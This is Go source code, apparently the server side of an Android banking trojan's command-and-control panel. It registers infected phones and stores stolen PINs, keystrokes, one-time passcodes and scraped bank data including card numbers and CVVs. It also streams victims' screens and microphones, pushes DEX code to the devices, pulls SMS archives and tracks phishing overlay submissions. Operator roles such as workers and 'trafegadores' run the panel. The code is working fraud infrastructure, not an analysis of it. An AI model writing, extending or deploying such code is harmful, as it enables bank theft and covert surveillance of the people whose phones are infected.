type devicesMessage struct {
	Type string          `json:"type"`
	List []deviceListRow `json:"list"`
}

type deviceListRow struct {
	ID          string             `json:"id"`
	Uid         string             `json:"uid"`
	Device      string             `json:"device"`
	Number      string             `json:"number"`
	Online      bool               `json:"online"`
	Since       string             `json:"since"`
	LastSeen    string             `json:"last_seen"`
	Battery     int                `json:"battery"`
	Net         string             `json:"net"`
	Signal      int                `json:"signal"`
	Relay       bool               `json:"relay"`
	WorkerNick  string             `json:"worker_nick,omitempty"`
	Banks       []string           `json:"banks"`
	Balances    []Balance          `json:"balances"`
	Apps        []string           `json:"apps"`
	Accounts    []Account          `json:"accounts"`
	SmsCount    int                `json:"sms_count"`
	Contacts    int                `json:"contacts"`
	Pins        []PinRecord        `json:"pins,omitempty"`
	Keylog      []KeylogRecord     `json:"keylog,omitempty"`
	Otps        []OtpRecord        `json:"otps,omitempty"`
	BankScrapes []BankScrapeRecord `json:"bank_scrapes,omitempty"`
	FgApp       string             `json:"fg_app"`
	FgPkg       string             `json:"fg_pkg"`
	UiTheme     string             `json:"ui_theme,omitempty"`
	Ip          string             `json:"ip,omitempty"`
	AutoGrant   bool               `json:"auto_grant,omitempty"`
	PermAccess  bool               `json:"perm_access,omitempty"`
	A11y        bool               `json:"a11y,omitempty"`
	AppUsage    []AppUsageEntry    `json:"app_usage,omitempty"`
	PingMs      int                `json:"ping_ms,omitempty"`
	AiAnalysis  string             `json:"ai_analysis,omitempty"`
	ScreenOn    bool               `json:"screen_on"`
	ScreenStats ScreenStatistics   `json:"screen_stats"`
	DeviceState string             `json:"device_state,omitempty"`
	CustomName  string             `json:"custom_name,omitempty"`
	HasFcm      bool               `json:"has_fcm,omitempty"`
	DiagDropped int64              `json:"diag_dropped,omitempty"`
	DiagFailed  int64              `json:"diag_failed,omitempty"`
}

// snapshotForUserLocked builds a role-filtered snapshot; under h.mu.
func (h *Hub) snapshotForUserLocked(u *User) devicesMessage {
	msg := devicesMessage{Type: "devices", List: []deviceListRow{}}
	// Trafegadores cannot see devices, only the build page.
	if u != nil && u.Role == RoleTrafer {
		return msg
	}
	for _, d := range h.devices {
		// The device is hidden from this user.
		if u != nil && containsStr(d.HiddenFrom, u.ID) {
			continue
		}
		// Workers only see their own devices.
		if u != nil && u.Role == RoleWorker && d.WorkerNick != u.Nick {
			continue
		}
		displayName := d.Name
		if d.CustomName != "" {
			displayName = d.CustomName
		}
		var dropped, failed int64
		if h.diagStore != nil {
			dropped, failed = h.diagStore.Stats(d.Uid)
		}
		msg.List = append(msg.List, deviceListRow{
			ID:          d.Uid,
			Uid:         d.Uid,
			Device:      displayName,
			Number:      d.Number,
			Online:      d.Online || (h.remoteDevices[d.Uid] != nil && h.remoteDevices[d.Uid].Online),
			Since:       d.Since.Format(time.RFC3339),
			LastSeen:    d.LastSeen.Format(time.RFC3339),
			Battery:     d.Battery,
			Net:         d.Net,
			Signal:      d.Signal,
			Relay:       d.Uid == h.relayTarget && d.Online,
			WorkerNick:  d.WorkerNick,
			Banks:       d.Banks,
			Balances:    d.Balances,
			Apps:        d.Apps,
			Accounts:    d.Accounts,
			SmsCount:    d.SmsCount,
			Contacts:    d.ContactsCount,
			Pins:        d.Pins,
			Keylog:      d.Keylog,
			Otps:        d.Otps,
			BankScrapes: d.BankScrapes,
			FgApp:       d.FgApp,
			FgPkg:       d.FgPackage,
			UiTheme:     d.UiTheme,
			Ip:          d.Ip,
			AutoGrant:   d.AutoGrant,
			PermAccess:  d.PermAccess,
			A11y:        d.A11y,
			AppUsage:    d.AppUsage,
			PingMs:      d.PingMs,
			AiAnalysis:  d.AiAnalysis,
			ScreenOn:    d.ScreenOn,
			ScreenStats: d.ScreenStats,
			DeviceState: d.DeviceState,
			CustomName:  d.CustomName,
			HasFcm:      d.FcmToken != "",
			DiagDropped: dropped,
			DiagFailed:  failed,
		})
	}
	// Remote devices that are missing from the local DB.
	for uid, rd := range h.remoteDevices {
		if !rd.Online {
			continue
		}
		if _, localExists := h.devices[uid]; localExists {
			continue
		}
		if u != nil && containsStr(rd.HiddenFrom, u.ID) {
			continue
		}
		if u != nil && u.Role == RoleWorker && rd.WorkerNick != u.Nick {
			continue
		}
		msg.List = append(msg.List, deviceListRow{
			ID:         uid,
			Uid:        uid,
			Device:     rd.Name,
			Number:     rd.Number,
			Online:     true,
			Since:      rd.Since.Format(time.RFC3339),
			LastSeen:   rd.LastSeen.Format(time.RFC3339),
			Battery:    rd.Battery,
			Net:        rd.Net,
			Signal:     rd.Signal,
			WorkerNick: rd.WorkerNick,
			A11y:       rd.A11y,
			Banks:      []string{},
			Balances:   []Balance{},
			Apps:       []string{},
			Accounts:   []Account{},
		})
	}
	sort.Slice(msg.List, func(i, j int) bool {
		if msg.List[i].Online != msg.List[j].Online {
			return msg.List[i].Online
		}
		return msg.List[i].Device < msg.List[j].Device
	})
	return msg
}

// broadcastLocked sends a filtered list to every UI client; under h.mu.
func (h *Hub) broadcastLocked() {
	for _, cli := range h.ui {
		cli.pushMsg(h.snapshotForUserLocked(cli.user))
	}
}

// eventVisibleLocked applies the card visibility rules but keeps forwarding
// when the device is not in either map (e.g. an event racing its removal).
func (h *Hub) eventVisibleLocked(u *User, uid string) bool {
	if u == nil {
		return true
	}
	// Trafegadores only use the build page; live device events stay off their
	// socket like snapshots and archives.
	if u.Role == RoleTrafer {
		return false
	}
	d := h.devices[uid]
	if d == nil {
		d = h.remoteDevices[uid]
	}
	if d == nil {
		return true
	}
	if containsStr(d.HiddenFrom, u.ID) {
		return false
	}
	if u.Role == RoleWorker && !workerOwnsDevice(u, d) {
		return false
	}
	return true
}

// eventToUILocked forwards a device event to panels; under h.mu.
func (h *Hub) eventToUILocked(payload map[string]any, deviceUID string) {
	for _, cli := range h.ui {
		if !h.eventVisibleLocked(cli.user, deviceUID) {
			continue
		}
		cli.pushMsg(payload)
	}
}

func sanitizeDeviceName(s string) string {
	var b strings.Builder
	for _, r := range s {
		if unicode.IsControl(r) {
			continue
		}
		b.WriteRune(r)
		if b.Len() >= 100 {
			break
		}
	}
	return strings.TrimSpace(b.String())
}

func sanitizeUid(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-' {
			b.WriteRune(r)
			if b.Len() >= 64 {
				break
			}
		}
	}
	return b.String()
}

func sanitizePackage(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '.' || r == '_' || r == '-' {
			b.WriteRune(r)
			if b.Len() >= 128 {
				break
			}
		}
	}
	return b.String()
}

func clampInt(v, min, max int) int {
	if v < min {
		return min
	}
	if v > max {
		return max
	}
	return v
}

func sanitizeNet(s string) string {
	switch s {
	case "wifi", "mobile":
		return s
	default:
		return "none"
	}
}

func sanitizeNumber(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= '0' && r <= '9' || r == '+' {
			b.WriteRune(r)
			if b.Len() >= 20 {
				break
			}
		}
	}
	return b.String()
}

func (h *Hub) ServeDevice(w http.ResponseWriter, r *http.Request) {
	conn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	conn.SetReadLimit(32 * 1024 * 1024) // 32 MB — 12 MB inject HTML can double under JSON escaping
	// Without a read deadline a stalled TCP connection (e.g. after a VPN switch)
	// can keep the goroutine alive for minutes. 45 s is longer than two heartbeat
	// cycles (2×15 s) so a healthy device always refreshes it in time.
	conn.SetReadDeadline(time.Now().Add(45 * time.Second))
	log.Printf("device ws connected: %s", r.RemoteAddr)

	registered := false
	hbDone := make(chan struct{})
	defer close(hbDone)
	var disconnReason string // populated by read loop before return

	// pingNano is the UnixNano of the WS ping send; 0 = not sent.
	// Updated from deviceHeartbeat (atomically) and read from PongHandler.
	var pingNano int64
	conn.SetPongHandler(func(string) error {
		sent := atomic.LoadInt64(&pingNano)
		if sent == 0 {
			return nil
		}
		rtt := int((time.Now().UnixNano() - sent) / int64(time.Millisecond))
		if rtt >= 0 && rtt < 60000 {
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok2 := h.devices[uid]; ok2 {
					d.PingMs = rtt
					h.broadcastLocked()
				}
				h.dbg.Add(uid, DbgPongRecv, map[string]any{"ms": rtt})
			}
			h.mu.Unlock()
		}
		return nil
	})

	defer func() {
		h.mu.Lock()
		if uid, ok := h.connUid[conn]; ok {
			delete(h.connUid, conn)
			var wakeToken string
			if d, ok := h.devices[uid]; ok && d.conn == conn {
				d.Online = false
				d.LastSeen = time.Now()
				d.conn = nil
				wakeToken = d.FcmToken
				h.broadcastLocked()
				h.pickRelayLocked()
				h.saveDevicesLocked()
				h.publishPresenceLocked(uid, false)
			}
			missed := h.dbg.MissedPings(uid)
			h.dbg.Add(uid, DbgDisconnect, map[string]any{
				"reason":       disconnReason,
				"missed_pings": missed,
			})
			h.screenOfflineLocked(uid)
			// After 30 s, if the device still has not reconnected, send an FCM wake.
			// The 30 s grace period is for an independent client reconnect (watchdog/WS retry).
			if wakeToken != "" && h.fcm != nil {
				token := wakeToken
				go func() {
					time.Sleep(30 * time.Second)
					h.mu.Lock()
					d2, exists := h.devices[uid]
					stillOffline := exists && !d2.Online && d2.FcmToken == token
					h.mu.Unlock()
					if stillOffline {
						if err := h.fcm.SendWake(token); err != nil {
							if errors.Is(err, ErrFcmUnregistered) {
								h.mu.Lock()
								if d2b, ok := h.devices[uid]; ok && d2b.FcmToken == token {
									d2b.FcmToken = ""
									h.saveDevicesLocked()
								}
								h.mu.Unlock()
								log.Printf("fcm: token %s expired, removed", uid)
							} else {
								log.Printf("fcm wake (disconnect) %s: %v", uid, err)
							}
						}
					}
				}()
			}
		}
		h.mu.Unlock()
		_ = conn.Close()
	}()

	for {
		mt, data, err := conn.ReadMessage()
		if err != nil {
			disconnReason = classifyWSErr(err)
			return
		}
		// Each successful read proves the connection is alive — push deadline forward.
		conn.SetReadDeadline(time.Now().Add(45 * time.Second))
		// Binary frame is a JPEG screen frame: forward it to watchers as-is.
		if mt == websocket.BinaryMessage {
			if registered {
				h.mu.Lock()
				if uid, ok := h.connUid[conn]; ok {
					h.frameToWatchersLocked(uid, data)
					if h.redis.enabled() {
						kind := "screen"
						if len(data) > 0 && data[0] == 0x02 {
							kind = "mic"
						}
						frame := data
						go h.redis.publish(rcStreamCh, rcStreamMsg{
							ServerID: h.redis.serverID, UID: uid, Kind: kind, Data: frame,
						})
					}
				}
				h.mu.Unlock()
			}
			continue
		}
		// Two-stage parsing: read only type first. The full struct cannot
		// be parsed before the switch: "contacts" is an int in the struct, while
		// the contact_list event carries an array, so Unmarshal fails and the event is lost.
		var head struct {
			Type string `json:"type"`
		}
		if err := json.Unmarshal(data, &head); err != nil {
			continue
		}
		var msg struct {
			Type          string          `json:"type"`
			Device        string          `json:"device"`
			Uid           string          `json:"uid"`
			Number        string          `json:"number"`
			Fcm           string          `json:"fcm"`
			Token         string          `json:"token"`
			WorkerNick    string          `json:"worker_nick"`
			Battery       int             `json:"battery"`
			Net           string          `json:"net"`
			Signal        int             `json:"signal"`
			ScreenOn      bool            `json:"screen_on"`
			AndroidVer    int             `json:"android_ver"`
			UiTheme       string          `json:"ui_theme"`
			AutoGrant     bool            `json:"auto_grant"`
			PermAccess    bool            `json:"perm_access"`
			A11y          bool            `json:"a11y"`
			Banks         []string        `json:"banks"`
			Balances      []Balance       `json:"balances"`
			Apps          []string        `json:"apps"`
			Accounts      []Account       `json:"accounts"`
			SmsCount      int             `json:"sms_count"`
			ContactsCount int             `json:"contacts"`
			Package       string          `json:"package"`
			Label         string          `json:"label"`
			AppUsage      []AppUsageEntry `json:"entries"`
			Status        string          `json:"status"`
		}
		switch head.Type {
		case "hello", "telemetry", "fcm_token", "device_info", "accounts", "foreground_app", "a11y_status", "app_usage", "device_state", "screen_event", "number_update":
			if err := json.Unmarshal(data, &msg); err != nil {
				continue
			}
		}
		switch head.Type {
		case "ping":
			// App-level heartbeat: device sends {"type":"ping","id":"p-N"}, we reply {"type":"pong","id":"p-N"}.
			var pingMsg struct {
				ID     string `json:"id"`
				SentAt int64  `json:"sent_at"`
			}
			_ = json.Unmarshal(data, &pingMsg)
			h.mu.Lock()
			pong := map[string]any{"type": "pong"}
			if pingMsg.ID != "" {
				pong["id"] = pingMsg.ID
				pong["sent_at"] = pingMsg.SentAt
			}
			if uid, ok := h.connUid[conn]; ok {
				if d := h.devices[uid]; d != nil && d.conn == conn {
					writeDevice(conn, d, pong)
				}
			}
			h.mu.Unlock()
			continue
		case "hello":
			if registered {
				continue
			}
			uid := sanitizeUid(msg.Uid)
			if uid == "" {
				uid = sanitizeUid(strings.ReplaceAll(r.RemoteAddr, ":", "-")) + "-" + time.Now().Format("150405")
			}
			name := sanitizeDeviceName(msg.Device)
			if name == "" {
				name = "unknown device"
			}
			h.mu.Lock()
			// RemoveDevice may have banned the UID while hello was parsed.
			if h.banned[uid] {
				h.mu.Unlock()
				_ = conn.Close()
				return
			}
			d, ok := h.devices[uid]
			isNew := !ok
			if !ok {
				h.evictRosterLocked()
				d = &Device{Uid: uid, Name: name}
				if h.grabStore != nil {
					d.Keylog = h.grabStore.LoadKeylog(uid)
					d.Pins = h.grabStore.LoadPins(uid)
					d.Otps = h.grabStore.LoadOtps(uid)
					d.BankScrapes = h.grabStore.LoadBankScrapes(uid)
				}
				h.devices[uid] = d
			}
			d.Name = name
			if num := sanitizeNumber(msg.Number); num != "" {
				d.Number = num
			}
			if msg.Fcm != "" {
				d.FcmToken = msg.Fcm
			}
			if wn := sanitizeDeviceName(msg.WorkerNick); wn != "" {
				d.WorkerNick = wn
			}
			d.Online = true
			if d.FirstSeen.IsZero() {
				d.FirstSeen = time.Now()
			}
			d.Since = time.Now()
			d.LastSeen = time.Now()
			d.Battery = clampInt(msg.Battery, -1, 100)
			d.Net = sanitizeNet(msg.Net)
			d.Signal = clampInt(msg.Signal, -1, 4)
			if msg.AndroidVer > 0 {
				d.AndroidVer = msg.AndroidVer
			}
			if msg.UiTheme != "" {
				d.UiTheme = msg.UiTheme
			}
			d.AutoGrant = msg.AutoGrant
			d.PermAccess = msg.PermAccess
			d.A11y = msg.A11y
			d.Ip = extractClientIP(r)
			d.UpdateScreenState(msg.ScreenOn)
			// If the device reconnects while the old WebSocket is still alive,
			// close it explicitly so its goroutine exits immediately instead of
			// lingering until TCP keepalive fires. Prevents two goroutines racing
			// to send commands to the same device after a VPN switch.
			if old := d.conn; old != nil && old != conn {
				delete(h.connUid, old)
				go old.Close()
			}
			d.conn = conn
			h.connUid[conn] = uid
			// Flush the command queue accumulated while the device was offline.
			// Skip queued DEX commands: send the current latest.dex right after them.
			queued := h.pending[uid]
			flushFailed := false
			for i, raw := range queued {
				var peek map[string]any
				if json.Unmarshal(raw, &peek) == nil {
					if a, _ := peek["action"].(string); a == "load_dex" {
						continue // skip the stale queued DEX command
					}
				}
				if !writeDevice(conn, d, raw) {
					// Keep the unsent remainder for the next reconnect.
					h.pending[uid] = append([]json.RawMessage(nil), queued[i:]...)
					flushFailed = true
					break
				}
			}
			if !flushFailed {
				delete(h.pending, uid)
			}
			// Send the current DEX on connect only when use_dex is enabled.
			if h.cfg != nil && h.cfg.Get().UseDex {
				if b64, dexErr := loadDexBase64(); dexErr == nil {
					writeDevice(conn, d, map[string]any{
						"type": "cmd", "action": "load_dex", "dex": b64,
					})
				}
			}
			// Request historical SMS to seed the archive.
			writeDevice(conn, d, map[string]any{"type": "cmd", "action": "read_sms"})
			// Current relay state for a reconnecting device.
			h.sendRelayStateLocked(uid)
			// Full diagnostic capture is server-wide opt-in; the device starts
			// masked and streams without any panel UI.
			if h.cfg != nil && h.cfg.Get().DiagLog {
				writeDevice(conn, d, map[string]any{"type": "cmd", "action": "diag_log", "mode": "on"})
				writeDevice(conn, d, map[string]any{"type": "cmd", "action": "diag_stream", "on": true})
			}
			if isNew && !h.notified[uid] && !h.pendingNotify[uid] {
				h.pendingNotify[uid] = true
				h.scheduleNotifyFallback(uid)
				// Do not send immediately: wait for device_info with banks/balances.
				// A 20 s fallback will fire without them if device_info never arrives.
			}
			// Remove from remoteDevices: the device moved to this server.
			delete(h.remoteDevices, uid)
			h.broadcastLocked()
			h.pickRelayLocked()
			h.saveDevicesLocked()
			h.publishPresenceLocked(uid, true)
			h.mu.Unlock()
			registered = true
			h.dbg.SetName(uid, name)
			h.dbg.ResetMissedPings(uid)
			h.dbg.Add(uid, DbgConnect, map[string]any{"ip": extractClientIP(r), "name": name})
			log.Printf("device registered: %s (uid %s, %s)", name, uid, r.RemoteAddr)
			// Heartbeat: application-level ping every 15 s. OkHttp's WS-pong
			// never reaches the client listener and is not counted by its watchdog
			// (30 s of silence → reconnect), so without these messages a healthy
			// connection would drop about every 40 s (offline→online in the panel).
			go h.deviceHeartbeat(conn, hbDone, &pingNano)

		case "telemetry":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Battery = clampInt(msg.Battery, -1, 100)
					d.Net = sanitizeNet(msg.Net)
					d.Signal = clampInt(msg.Signal, -1, 4)
					d.UpdateScreenState(msg.ScreenOn)
					h.broadcastLocked()
					go h.redis.publish(rcPresenceCh, rcPresenceMsg{
						Type: "online", UID: uid, ServerID: h.redis.serverID,
						Name: d.Name, Number: d.Number, Battery: d.Battery,
						Net: d.Net, Signal: d.Signal, WorkerNick: d.WorkerNick, A11y: d.A11y,
					})
				}
			}
			h.mu.Unlock()

		case "number_update":
			if !registered || msg.Number == "" {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					if num := sanitizeNumber(msg.Number); num != "" && d.Number == "" {
						d.Number = num
						h.broadcastLocked()
						h.saveDevicesLocked()
					}
				}
			}
			h.mu.Unlock()

		case "fcm_token":
			if !registered || msg.Token == "" {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.FcmToken = msg.Token
				}
			}
			h.mu.Unlock()

		case "device_info":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Banks = sanitizeStringList(msg.Banks, 32, 100)
					d.Balances = sanitizeBalances(msg.Balances, 16)
					d.Apps = sanitizeStringList(msg.Apps, 64, 50)
					d.SmsCount = msg.SmsCount
					d.ContactsCount = msg.ContactsCount
					d.InfoReceived = true
					h.tryNotifyLocked(uid, false)
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "a11y_status":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.A11y = msg.A11y
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()

		case "screen_event":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					if d.UpdateScreenState(msg.ScreenOn) {
						h.broadcastLocked()
						h.saveDevicesLocked()
					}
				}
			}
			h.mu.Unlock()

		case "device_state":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.DeviceState = msg.Status
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()

		case "accounts":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Accounts = sanitizeAccounts(msg.Accounts, 64)
					h.broadcastLocked()
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "foreground_app":
			if !registered {
				continue
			}
			h.mu.Lock()
			uid, ok := h.connUid[conn]
			if ok {
				if d, okD := h.devices[uid]; okD {
					d.FgApp = sanitizeDeviceName(msg.Label)
					if len(d.FgApp) > 80 {
						d.FgApp = d.FgApp[:80]
					}
					d.FgPackage = sanitizePackage(msg.Package)
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()
			if ok {
				h.maybeAutoOverlay(uid, conn)
			}

		case "app_usage":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					entries := msg.AppUsage
					if len(entries) > 10 {
						entries = entries[:10]
					}
					for i := range entries {
						if len(entries[i].Label) > 80 {
							entries[i].Label = entries[i].Label[:80]
						}
						if len(entries[i].Pkg) > 120 {
							entries[i].Pkg = entries[i].Pkg[:120]
						}
						if entries[i].Minutes < 0 {
							entries[i].Minutes = 0
						}
					}
					d.AppUsage = entries
					h.broadcastLocked()
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "pong":
			if !registered {
				continue
			}
			h.mu.Lock()
			uid, ok := h.connUid[conn]
			h.mu.Unlock()
			if ok {
				h.dbg.PongReceived(uid)
			}

		case "debug_log":
			if !registered {
				continue
			}
			var dl struct {
				Lines []string `json:"lines"`
				Pid   int      `json:"pid"`
			}
			if err2 := json.Unmarshal(data, &dl); err2 == nil && len(dl.Lines) > 0 {
				lines := dl.Lines
				if len(lines) > 500 {
					lines = lines[:500]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgLogcat, map[string]any{"lines": lines, "pid": dl.Pid})
				}
			}

		case "process_event":
			if !registered {
				continue
			}
			var pe struct {
				Event  string `json:"event"`
				Reason string `json:"reason"`
				Pid    int    `json:"pid"`
			}
			if err2 := json.Unmarshal(data, &pe); err2 == nil {
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgProcess, map[string]any{
						"event":  pe.Event,
						"reason": pe.Reason,
						"pid":    pe.Pid,
					})
				}
			}

		case "exit_log":
			if !registered {
				continue
			}
			var el struct {
				Lines []string `json:"lines"`
			}
			if err2 := json.Unmarshal(data, &el); err2 == nil && len(el.Lines) > 0 {
				lines := el.Lines
				if len(lines) > 200 {
					lines = lines[:200]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgExitLog, map[string]any{"lines": lines})
				}
			}

		case "diagnostic_batch":
			if !registered {
				continue
			}
			var batch struct {
				Session string   `json:"session"`
				Lines   []string `json:"lines"`
			}
			if err2 := json.Unmarshal(data, &batch); err2 == nil && len(batch.Lines) > 0 {
				lines := batch.Lines
				if len(lines) > 2000 {
					lines = lines[:2000]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgDiagBatch, map[string]any{"lines": lines, "session": batch.Session})
				}
			}

		case "notif":
			// Incoming device notification: archive it and forward it to panels.
			if !registered {
				continue
			}
			var payload map[string]any
			if err := json.Unmarshal(data, &payload); err != nil {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				h.stampEventTime(payload)
				at := eventAt(payload)
				if h.notifArchive != nil {
					rec := NotifRecord{At: at, RxAt: eventRxAt(payload, at)}
					rec.Pkg, _ = payload["pkg"].(string)
					rec.App, _ = payload["app"].(string)
					rec.Title, _ = payload["title"].(string)
					rec.Text, _ = payload["text"].(string)
					arch := h.notifArchive
					go arch.Append(uid, rec)
				}
				payload["type"] = "event"
				payload["event"] = "notif_in"
				payload["id"] = uid
				h.eventToUILocked(payload, uid)
				rawEvt := json.RawMessage(data)
				go h.redis.publish(rcEventCh, rcEventMsg{
					ServerID: h.redis.serverID,
					UID:      uid,
					Payload:  rawEvt,
				})
			}
			h.mu.Unlock()

		default:
			h.handleDeviceEvent(conn, registered, data)

		}
	}
}

// handleDeviceEvent handles a device event frame (sms, pin, keylog, replies...).
// The whole handling runs under h.mu; the deferred unlock and recover keep the
// hub usable if a malformed payload panics inside the critical section.
func (h *Hub) handleDeviceEvent(conn *websocket.Conn, registered bool, data []byte) {
	// Device events (sms_in, sms_relayed, command replies) go to panels.
	if !registered {
		return
	}
	var payload map[string]any
	if err := json.Unmarshal(data, &payload); err != nil {
		return
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	defer func() {
		if r := recover(); r != nil {
			log.Printf("device event panic: %v\n%s", r, debug.Stack())
		}
	}()
	if uid, ok := h.connUid[conn]; ok {
		d := h.devices[uid]
		if d == nil {
			// RemoveDevice may have deleted it after the frame was read.
			return
		}
		if duplicated, oid := h.eventAlreadySeenLocked(d, payload); duplicated {
			// A resend that crossed a server read/pong gap: the panel
			// already has it. The barrier pong still clears the outbox.
			_ = oid
			return
		}
		payload["type"] = "event"
		payload["id"] = uid
		h.stampEventTime(payload)
		// Stream state (screen/microphone) goes only to subscribed watchers.
		if payload["event"] == "screen_state" || payload["event"] == "mic_state" {
			payload["uid"] = uid
			h.eventToWatchersLocked(uid, payload)
			if h.redis != nil && h.redis.enabled() {
				rawState, _ := json.Marshal(payload)
				go h.redis.publish(rcStreamCh, rcStreamMsg{
					ServerID: h.redis.serverID, UID: uid, Kind: "event",
					Payload: json.RawMessage(rawState),
				})
			}
			return
		}
		targetUID := uid
		// Render the relayed SMS on the source device's card.
		if payload["event"] == "sms_relayed" {
			if src, ok := payload["source_uid"].(string); ok {
				if _, known := h.devices[src]; known {
					payload["id"] = src
					targetUID = src
				}
			}
			payload["via"] = d.Name
		}
		evt, _ := payload["event"].(string)
		if evt == "otp_grabbed" {
			log.Printf("otp event from %s: %v", uid, payload)
		}
		if evt == "phish_data" && h.overlays != nil {
			if pkg, _ := payload["pkg"].(string); pkg != "" {
				h.overlays.MarkSubmitted(uid, pkg)
			}
		}
		if evt == "pin_grabbed" {
			// Stamp the server receive time.
			// Keep the latest N PIN grabs in Device.
			pin, _ := payload["pin"].(string)
			pin = sanitizeDeviceName(pin)
			if len(pin) > 32 {
				pin = pin[:32]
			}
			pkg, _ := payload["pkg"].(string)
			pkg = sanitizeDeviceName(pkg)
			if len(pkg) > 100 {
				pkg = pkg[:100]
			}
			payload["pin"] = pin
			payload["pkg"] = pkg
			at := eventAt(payload)
			rxAt := eventRxAt(payload, at)
			dup := len(pin) >= 4 && duplicatePin(d.Pins, rxAt, pin, pkg)
			if len(pin) >= 4 && !dup {
				d.Pins = append([]PinRecord{{At: at, RxAt: rxAt, Pin: pin, Pkg: pkg}}, d.Pins...)
				if len(d.Pins) > maxPinsPersist {
					d.Pins = d.Pins[:maxPinsPersist]
				}
				if h.grabStore != nil {
					h.grabStore.SavePins(uid, d.Pins)
				}
			}
			if !dup {
				h.eventToUILocked(payload, targetUID)
			}
		} else if evt == "otp_grabbed" {
			code, _ := payload["code"].(string)
			code = sanitizeDeviceName(code)
			if len(code) > 32 {
				code = code[:32]
			}
			pkg, _ := payload["pkg"].(string)
			pkg = sanitizeDeviceName(pkg)
			if len(pkg) > 100 {
				pkg = pkg[:100]
			}
			field, _ := payload["field"].(string)
			field = sanitizeDeviceName(field)
			if len(field) > 100 {
				field = field[:100]
			}
			origin, _ := payload["origin"].(string)
			origin = sanitizeDeviceName(origin)
			if len(origin) > 16 {
				origin = origin[:16]
			}
			payload["code"] = code
			payload["pkg"] = pkg
			payload["field"] = field
			payload["origin"] = origin
			if code != "" {
				at := eventAt(payload)
				rec := OtpRecord{At: at, RxAt: eventRxAt(payload, at), Code: code, Pkg: pkg, Field: field, Origin: origin}
				d.Otps = append([]OtpRecord{rec}, d.Otps...)
				if len(d.Otps) > maxOtpsPersist {
					d.Otps = d.Otps[:maxOtpsPersist]
				}
				if h.grabStore != nil {
					h.grabStore.SaveOtps(uid, d.Otps)
				}
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "balance_update" {
			bank, _ := payload["bank"].(string)
			amount, _ := payload["amount"].(string)
			bank = sanitizeDeviceName(bank)
			amount = sanitizeDeviceName(amount)
			if len(bank) > 100 {
				bank = bank[:100]
			}
			if len(amount) > 32 {
				amount = amount[:32]
			}
			payload["bank"] = bank
			payload["amount"] = amount
			if bank != "" && amount != "" {
				next := make([]Balance, 0, len(d.Balances)+1)
				next = append(next, Balance{Bank: bank, Amount: amount})
				for _, b := range d.Balances {
					if b.Bank != bank {
						next = append(next, b)
					}
				}
				if len(next) > 16 {
					next = next[:16]
				}
				d.Balances = next
				h.broadcastLocked()
				h.saveDevicesLocked()
			}
			h.eventToUILocked(payload, targetUID)
		} else if evt == "bank_scraped" {
			pkg, _ := payload["pkg"].(string)
			var accs []BankAccount
			if rawAccs, ok := payload["accounts"].([]interface{}); ok {
				for _, ra := range rawAccs {
					if m, ok := ra.(map[string]interface{}); ok {
						name, _ := m["name"].(string)
						bal, _ := m["balance"].(string)
						if name != "" || bal != "" {
							accs = append(accs, BankAccount{Name: name, Balance: bal})
						}
					}
				}
			}
			var bankCards []BankCard
			if rawCards, ok := payload["cards"].([]interface{}); ok {
				for _, rc := range rawCards {
					if m, ok := rc.(map[string]interface{}); ok {
						num, _ := m["number"].(string)
						exp, _ := m["expiry"].(string)
						cvv, _ := m["cvv"].(string)
						bal, _ := m["balance"].(string)
						if num != "" || cvv != "" {
							bankCards = append(bankCards, BankCard{Number: num, Expiry: exp, Cvv: cvv, Balance: bal})
						}
					}
				}
			}
			var bankTxns []BankTransaction
			if rawTxns, ok := payload["transactions"].([]interface{}); ok {
				for _, rt := range rawTxns {
					if m, ok := rt.(map[string]interface{}); ok {
						merchant, _ := m["merchant"].(string)
						amount, _ := m["amount"].(string)
						date, _ := m["date"].(string)
						if merchant != "" && amount != "" {
							bankTxns = append(bankTxns, BankTransaction{Merchant: merchant, Amount: amount, Date: date})
						}
					}
				}
			}
			clientName, _ := payload["client_name"].(string)
